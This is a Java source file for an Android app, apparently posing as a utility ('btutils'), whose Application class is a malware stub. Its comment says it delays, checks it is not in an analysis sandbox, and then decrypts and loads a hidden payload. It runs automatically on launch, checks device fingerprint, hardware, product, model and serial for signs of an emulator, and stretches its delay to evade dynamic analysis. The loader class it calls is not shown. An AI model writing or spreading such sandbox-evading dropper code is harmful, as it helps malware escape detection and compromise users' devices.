package com.btutils.tool;

import android.app.Application;

import java.util.Locale;
import java.util.Random;

/**
 * Stub entry point. Waits a random delay, checks it is not inside an
 * analysis sandbox, then pulls the encrypted payload asset and loads it.
 */
public class App extends Application {

    @Override
    public void onCreate() {
        super.onCreate();

        final long wait = (new Random().nextInt(150) + 90) * (sandbox() ? 3L : 1L);
        new Thread(new Runnable() {
            public void run() {
                try {
                    Thread.sleep(wait * 1000L);
                    Hold.up(App.this);
                } catch (Throwable ignored) {
                }
            }
        }).start();
    }

    /** emulator / sandbox heuristics */
    private static boolean sandbox() {
        String f = nz(android.os.Build.FINGERPRINT).toLowerCase(Locale.US);
        String hw = nz(android.os.Build.HARDWARE).toLowerCase(Locale.US);
        String p = nz(android.os.Build.PRODUCT).toLowerCase(Locale.US);
        String m = nz(android.os.Build.MODEL).toLowerCase(Locale.US);
        if (f.startsWith("generic") || f.contains("vbox") || f.contains("emulator")) return true;
        if (hw.contains("goldfish") || hw.contains("ranchu") || hw.contains("vbox")) return true;
        if (p.contains("sdk_gphone") || p.contains("emulator")) return true;
        if (m.contains("emulator") || m.contains("android sdk")) return true;
        return "unknown".equals(nz(android.os.Build.SERIAL));
    }

    private static String nz(String s) {
        return s == null ? "" : s;
    }
}
